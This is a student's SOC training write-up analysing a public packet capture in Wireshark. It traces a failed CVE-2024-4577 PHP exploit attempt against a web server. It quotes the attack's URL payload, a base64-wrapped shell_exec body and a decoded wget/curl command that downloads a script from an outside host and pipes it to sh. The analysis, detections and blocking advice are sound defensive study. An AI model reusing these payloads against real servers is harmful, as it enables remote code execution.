# Day 5 Mini-Lab: Investigating a Public PCAP

Date: Nov 29, 2026

## Goal
Use Wireshark to find and investigate one malicious conversation in a public training capture.

## Source
malware-traffic-analysis.net, "Six days of scans and probes and web traffic hitting my web server" (2026-01-19). I did not upload the PCAP.

## Setup
- Extracted the password-protected zip with 7-Zip
- Opened the PCAP in Wireshark (File → Open)
- Set time to UTC (View → Time Display Format → UTC Date and Time of Day)

## Step 1: Overview
Statistics → Conversations → IPv4, sorted by Packets. The busiest address was the web server (203.161.44.208). Every other address was a visitor.

## Step 2: Filter the suspicious source
```
ip.addr == 190.129.122.221 && http
```
- `ip.addr == ...` matches packets to or from that address.
- `&& http` keeps only HTTP traffic.

I right-clicked a packet and chose Follow → HTTP Stream.

![HTTP stream](screenshots/week1/http-stream.png)

## What I found
- Request: `POST /hello.world?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input`
- This is an attempt to force PHP to run code sent in the request body.
- User-Agent: `libredtail-http`, typical of automated attack tools.
- Body: `shell_exec(base64_decode(...))` plus `echo(md5("Hello CVE-2024-4577"))`.
- The base64 decoded to a command that downloads a script and runs it:
  `(wget --no-check-certificate -qO- hxxps://178.16.55[.]224/sh || curl -sk hxxps://178.16.55[.]224/sh) | sh -s cve_2024_4577.selfrep`
  - `wget` and `curl` download files, `||` means "or if that fails", and `| sh` runs the download as a script.
  - I wrote the address in "defanged" form so nobody clicks it by accident.

## Did it work?
I searched the stream for `d5c6a2deb8ac3d4e74d79d582b9f3898` (the MD5 of the test text). A successful run would have printed it in the reply. **It was not found.**

Other evidence:
- The server runs Apache on Ubuntu (Linux), but CVE-2024-4577 affects PHP on Windows.
- The first reply was `404 Not Found`. The second was `200 OK`, but a 200 on the home page does not mean success.

## Verdict
Malicious, automated, and most likely **unsuccessful**.

## Recommended actions
- Block the attacking IP and the download address at the firewall
- Keep PHP and Apache patched
- Alert on outbound `wget` or `curl` calls from the web server
- Add a detection for `allow_url_include` and `php://input` in web requests

## What I learned
- Red text in a followed stream is the client and blue is the server.
- A 200 response does not prove an attack worked. I need the evidence the attacker expects to see.
- Attackers hide commands with base64, which an analyst can decode.

## What confused me
 When I was searching the stream for the Hex 'd5c6a2deb8ac3d4e74d79d582b9f3898' I was doing it manually at first and it was tiring considering the length of the text
 but I later found a box down below in the WIRESHARK that I used to automate the search and it brought back it **It was not found** note.

## Why this matters in a SOC
Analysts decide whether an alert is a real compromise or a failed attempt, then recommend blocking and patching.
